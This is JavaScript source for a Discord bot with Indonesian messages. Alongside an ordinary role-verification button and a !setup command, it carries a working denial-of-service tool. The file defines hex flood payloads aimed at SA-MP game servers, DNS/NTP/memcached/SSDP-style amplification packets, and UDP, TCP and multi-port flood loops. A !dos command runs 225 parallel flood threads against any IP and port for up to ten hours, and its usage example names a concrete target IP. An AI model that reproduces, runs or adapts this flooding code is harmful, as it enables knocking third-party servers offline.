const fs = require('fs');
const path = require('path');
const http = require('http');
const dgram = require('dgram');
const net = require('net');
const {
  Client, Events, GatewayIntentBits, ActivityType, PermissionFlagsBits, MessageFlags,
  ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder,
} = require('discord.js');

try { process.loadEnvFile(path.join(__dirname, '.env')); } catch {}

const TOKEN = process.env.TOKEN;
const PORT = Number(process.env.PORT || 8000);
const CONFIG_FILE = path.join(__dirname, 'config.json');
const HIJAU = 0x2ecc71;
const MERAH = 0xe74c3c;

const loadConfig = () =>
  fs.existsSync(CONFIG_FILE) ? JSON.parse(fs.readFileSync(CONFIG_FILE, 'utf8')) : {};
const saveConfig = (data) => fs.writeFileSync(CONFIG_FILE, JSON.stringify(data, null, 2));
const embed = (teks, warna) => new EmbedBuilder().setDescription(teks).setColor(warna);

// ============ DDoS PAYLOADS ============
const Pacotes = [
  Buffer.from('53414d5090d91d4d611e700a465b00', 'hex'),
  Buffer.from('53414d509538e1a9611e63', 'hex'),
  Buffer.from('53414d509538e1a9611e69', 'hex'),
  Buffer.from('53414d509538e1a9611e72', 'hex'),
  Buffer.from('081e62da', 'hex'),
  Buffer.from('081e77da', 'hex'),
  Buffer.from('081e4dda', 'hex'),
  Buffer.from('021efd40', 'hex'),
  Buffer.from('081e7eda', 'hex'),
];

// ============ MULTI-VECTOR PAYLOADS ============
const AMP_PAYLOADS = {
  dns: Buffer.from('0000000000000000000000000000000000000000000000000000000000000000', 'hex'),
  ntp: Buffer.from('e30004fa00000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000', 'hex'),
  memcached: Buffer.from('00000000000000010000000000000000', 'hex'),
  ssdp: Buffer.from('4d2d534541524348202a20485454502f312e310d0a484f53543a203233392e3235352e3235352e3235303a313930300d0a4d414e3a2022737364703a646973636f766572220d0a4d583a20330d0a53543a2075726e3a736368656d61732d75706e702d6f72673a6465766963653a496e7465726e6574476174657761794465766963653a310d0a0d0a', 'hex'),
  chargen: Buffer.from('7b224445425547223a22454e41424c4544227d', 'hex'),
};

// ============ DDoS STATE ============
let dosRunning = false;
let dosAbort = false;
let dosStats = { sent: 0, errors: 0, tcpSent: 0, tcpErrors: 0, ampSent: 0, ampErrors: 0 };
let dosStartTime = 0;
let dosEndTime = 0;

// ============ UDP FLOOD (SA-MP payload) ============
function udpFlood(ip, port, threadId) {
  const loop = () => {
    if (!dosRunning || dosAbort || Date.now() >= dosEndTime) return;
    try {
      const sock = dgram.createSocket('udp4');
      const msg = Pacotes[Math.floor(Math.random() * 3)];
      sock.send(msg, port, ip, (err) => {
        if (err) dosStats.errors++;
        else dosStats.sent++;
        try { sock.close(); } catch {}
      });

      const p = Number(port);
      if (p === 7777) { const s = dgram.createSocket('udp4'); s.send(Pacotes[5], p, ip, () => { try { s.close(); } catch {} }); }
      else if (p === 7796) { const s = dgram.createSocket('udp4'); s.send(Pacotes[4], p, ip, () => { try { s.close(); } catch {} }); }
      else if (p === 7771) { const s = dgram.createSocket('udp4'); s.send(Pacotes[6], p, ip, () => { try { s.close(); } catch {} }); }
      else if (p === 7784) { const s = dgram.createSocket('udp4'); s.send(Pacotes[7], p, ip, () => { try { s.close(); } catch {} }); }
      else if (p === 1111) { const s = dgram.createSocket('udp4'); s.send(Pacotes[8], p, ip, () => { try { s.close(); } catch {} }); }
    } catch {}
    setImmediate(loop);
  };
  loop();
}

// ============ TCP SYN FLOOD ============
function tcpFlood(ip, port, threadId) {
  const loop = () => {
    if (!dosRunning || dosAbort || Date.now() >= dosEndTime) return;
    try {
      const sock = new net.Socket();
      sock.setTimeout(2000);
      sock.on('error', () => { dosStats.tcpErrors++; try { sock.destroy(); } catch {} });
      sock.on('close', () => { try { sock.destroy(); } catch {} });
      sock.connect(port, ip, () => {
        dosStats.tcpSent++;
        try { sock.write(Buffer.alloc(1024, 'A')); } catch {}
        setTimeout(() => { try { sock.destroy(); } catch {} }, 100);
      });
    } catch {}
    setTimeout(loop, 1);
  };
  loop();
}

// ============ AMPLIFICATION FLOOD ============
function ampFlood(ip, port, threadId) {
  const keys = Object.keys(AMP_PAYLOADS);
  const loop = () => {
    if (!dosRunning || dosAbort || Date.now() >= dosEndTime) return;
    try {
      const sock = dgram.createSocket('udp4');
      const msg = AMP_PAYLOADS[keys[threadId % keys.length]];
      sock.send(msg, port, ip, (err) => {
        if (err) dosStats.ampErrors++;
        else dosStats.ampSent++;
        try { sock.close(); } catch {}
      });
    } catch {}
    setImmediate(loop);
  };
  loop();
}

// ============ ULTRA FLOOD (gabungan semua) ============
function startDos(ip, port, durationMinutes, onProgress, onFinish) {
  if (dosRunning) return null;
  dosRunning = true;
  dosAbort = false;
  dosStats = { sent: 0, errors: 0, tcpSent: 0, tcpErrors: 0, ampSent: 0, ampErrors: 0 };
  dosStartTime = Date.now();
  dosEndTime = dosStartTime + durationMinutes * 60 * 1000;

  // 100 thread UDP SA-MP
  for (let i = 0; i < 100; i++) udpFlood(ip, port, i);
  // 50 thread TCP
  for (let i = 0; i < 50; i++) tcpFlood(ip, port, i);
  // 50 thread Amp
  for (let i = 0; i < 50; i++) ampFlood(ip, port, i);
  // 25 thread TCP ke port 80/443/22/23/53 buat brute protocol
  const altPorts = [80, 443, 22, 23, 53, 8080, 3306, 445];
  for (let i = 0; i < 25; i++) {
    const ap = altPorts[i % altPorts.length];
    tcpFlood(ip, ap, 100 + i);
  }

  // Progress update
  if (onProgress) {
    const progressTimer = setInterval(() => {
      if (!dosRunning || dosAbort) { clearInterval(progressTimer); return; }
      const remaining = Math.max(0, dosEndTime - Date.now());
      const elapsed = Date.now() - dosStartTime;
      onProgress(dosStats, elapsed, remaining);
    }, 30000);
  }

  // Finish timer
  const finishTimer = setInterval(() => {
    if (!dosRunning || dosAbort || Date.now() >= dosEndTime) {
      clearInterval(finishTimer);
      dosRunning = false;
      if (onFinish) onFinish(dosStats, Date.now() - dosStartTime);
    }
  }, 1000);

  return true;
}

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMembers,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
  ],
});

client.once(Events.ClientReady, (c) => {
  console.log(`Logged in as ${c.user.tag} (ID: ${c.user.id})`);
  console.log(`Connected to ${c.guilds.cache.size} server(s)`);
  c.user.setActivity('verifikasi Role ', { type: ActivityType.Playing });
});

// ============ VERIFY BUTTON ============
client.on(Events.InteractionCreate, async (i) => {
  if (!i.isButton() || i.customId !== 'verify_button' || !i.inGuild()) return;
  try {
    await i.deferReply({ flags: MessageFlags.Ephemeral });
    const { guild, member } = i;
    const dm = async (e) => {
      try { await member.send({ embeds: [e] }); await i.deleteReply(); }
      catch { await i.editReply({ embeds: [e] }); }
    };
    const roleId = loadConfig()[guild.id];
    if (!roleId) return await dm(embed('❌ Role verifikasi belum diatur. Minta admin Untuk men set up Role`.', MERAH));
    const role = guild.roles.cache.get(roleId);
    if (!role) return await dm(embed('❌ Role tidak ditemukan di server. Minta admin jalankan `!setup @role` ulang.', MERAH));
    if (member.roles.cache.has(role.id)) return await dm(embed('✅ Kamu sudah MENDAPATKAN ROLE', HIJAU));
    try { await member.roles.add(role, 'Verifikasi tombol'); }
    catch { return await dm(embed('❌ Bot tidak punya izin untuk memberikan role. Pastikan posisi role bot lebih tinggi dari role yang dituju.', MERAH)); }
    const berhasil = embed(`Halo ${member}, kamu berhasil diverifikasi di **${guild.name}**!\n\nRole **${role.name}** telah diberikan. Selamat bergabung! 🎉`, HIJAU).setTitle('✅ Verifikasi Berhasil!').setFooter({ text: guild.name });
    if (guild.icon) berhasil.setThumbnail(guild.iconURL());
    await dm(berhasil);
    console.log(`Verified: ${member.user.tag} (${member.id}) → ${role.name} (${role.id})`);
  } catch (err) { console.error('Gagal verifikasi:', err); }
});

// ============ MESSAGE COMMANDS ============
client.on(Events.MessageCreate, async (msg) => {
  if (msg.author.bot || !msg.guild) return;
  const [perintah, ...sisa] = msg.content.trim().split(/\s+/);

  // ============ !dos [ip] [port] [waktu_menit] ============
  if (perintah === '!dos') {
    try {
      if (!msg.member.permissions.has(PermissionFlagsBits.Administrator)) {
        return msg.reply('❌ Kamu tidak punya izin untuk perintah ini.');
      }
      if (dosRunning) {
        return msg.reply('⚠️ DDoS sedang berjalan. Ketik `!dosstop` buat stop.');
      }
      const [ip, portStr, waktuStr] = sisa;
      const port = Number(portStr);
      const waktuMenit = Number(waktuStr);

      if (!ip || !portStr || !waktuStr) {
        return msg.reply('❌ Cara pakai: `!dos [ip] [port] [waktu_menit]`\nContoh: `!dos 64.235.37.34 7003 60` (60 menit)');
      }
      if (isNaN(port) || port < 1 || port > 65535) return msg.reply('❌ Port harus 1-65535.');
      if (isNaN(waktuMenit) || waktuMenit < 1 || waktuMenit > 600) return msg.reply('❌ Waktu harus 1-600 menit (maks 10 jam).');

      const statusMsg = await msg.reply(
        `🚀 **DDoS ULTRA-BRUTAL dimulai!**\n` +
        `🎯 Target: \`${ip}:${port}\`\n` +
        `⏱️ Waktu: **${waktuMenit} menit**\n` +
        `⚡ Vektor: UDP SA-MP (100) + TCP SYN (50) + Amp (50) + Alt-Port (25)\n` +
        `📊 Total: **225 threads** parallel\n` +
        `🔧 Multi-vector: SA-MP packet + TCP SYN + DNS/NTP/Memcached/SSDP Amp\n` +
        `⏳ Update progress tiap 30 detik...`
      );

      startDos(
        ip, port, waktuMenit,
        (stats, elapsed, remaining) => {
          const elapsedMin = (elapsed / 60000).toFixed(1);
          const remainMin = (remaining / 60000).toFixed(1);
          statusMsg.edit(
            `🚀 **DDoS ULTRA-BRUTAL - PROGRESS**\n` +
            `🎯 Target: \`${ip}:${port}\`\n` +
            `⏱️ Elapsed: ${elapsedMin}m / Remaining: ${remainMin}m\n` +
            `📤 UDP sent: ${stats.sent.toLocaleString()} | err: ${stats.errors}\n` +
            `📤 TCP sent: ${stats.tcpSent.toLocaleString()} | err: ${stats.tcpErrors}\n` +
            `📤 Amp sent: ${stats.ampSent.toLocaleString()} | err: ${stats.ampErrors}\n` +
            `⏳ Use \`!dosstop\` to stop.`
          ).catch(() => {});
        },
        (stats, durationMs) => {
          const durMin = (durationMs / 60000).toFixed(1);
          statusMsg.edit(
            `✅ **DDoS SELESAI**\n` +
            `🎯 Target: \`${ip}:${port}\`\n` +
            `⏱️ Durasi: ${durMin} menit\n\n` +
            `**📊 STATS:**\n` +
            `UDP: ${stats.sent.toLocaleString()} sent | ${stats.errors} err\n` +
            `TCP: ${stats.tcpSent.toLocaleString()} sent | ${stats.tcpErrors} err\n` +
            `Amp: ${stats.ampSent.toLocaleString()} sent | ${stats.ampErrors} err\n` +
            `**Total: ${(stats.sent + stats.tcpSent + stats.ampSent).toLocaleString()} packets**`
          ).catch(() => {});
        }
      );
    } catch (err) {
      console.error(err);
      msg.reply(`❌ Error: ${err.message}`).catch(() => {});
    }
    return;
  }

  // ============ !dosstop ============
  if (perintah === '!dosstop') {
    if (!msg.member.permissions.has(PermissionFlagsBits.Administrator)) {
      return msg.reply('❌ Kamu tidak punya izin.');
    }
    if (!dosRunning) return msg.reply('⚠️ Tidak ada DDoS yang sedang berjalan.');
    dosAbort = true;
    dosRunning = false;
    return msg.reply('🛑 DDoS dihentikan.');
  }

  // ============ !setup @role ============
  if (perintah !== '!setup') return;

  const balas = async (teks, detik) => {
    const kirim = await msg.channel.send(teks);
    setTimeout(() => kirim.delete().catch(() => {}), detik * 1000);
  };

  try {
    if (!msg.member.permissions.has(PermissionFlagsBits.Administrator)) {
      return await balas('❌ Kamu tidak punya izin untuk perintah ini.', 5);
    }
    const teks = sisa.join(' ');
    if (!teks) return await balas('❌ Cara pakai: `!setup @role` — mention role yang ingin diberikan saat verifikasi.', 8);

    const id = teks.match(/^(?:<@&)?(\d{17,20})>?$/)?.[1];
    const role = id ? msg.guild.roles.cache.get(id) : msg.guild.roles.cache.find((r) => r.name === teks);
    if (!role) return await balas('❌ Role tidak ditemukan. Pastikan kamu mention rolenya langsung, contoh: `!setup @Member`', 8);

    const config = loadConfig();
    config[msg.guild.id] = role.id;
    saveConfig(config);

    const panel = embed(`Selamat datang di **${msg.guild.name}**!\n\nTekan tombol di bawah untuk memverifikasi diri kamu dan akan MENDAPATKAN ROLE`, HIJAU).setTitle('🔒 Verifikasi ROLE').setFooter({ text: `${msg.guild.name} • Sistem Verifikasi ©SANZZLUA` });
    if (msg.guild.icon) panel.setThumbnail(msg.guild.iconURL());

    const tombol = new ActionRowBuilder().addComponents(
      new ButtonBuilder().setCustomId('verify_button').setLabel('✅ Verifikasi').setStyle(ButtonStyle.Success),
    );

    await msg.delete().catch(() => console.log('Tidak bisa hapus pesan (butuh izin Manage Messages)'));
    await msg.channel.send({ embeds: [panel], components: [tombol] });
  } catch (err) {
    console.error(err);
    await balas(`❌ Terjadi kesalahan: ${err.message}`, 8).catch(() => {});
  }
});

// ============ HEALTH SERVER ============
http.createServer((req, res) => {
  const ok = req.url === '/' || req.url === '/healthz';
  res.writeHead(ok ? 200 : 404);
  res.end(ok ? `OK | DDoS: ${dosRunning ? 'RUNNING' : 'idle'} | sent: ${dosStats.sent + dosStats.tcpSent + dosStats.ampSent}` : 'Not found');
}).listen(PORT, () => console.log(`Health server running on port ${PORT}`));

client.login(TOKEN);
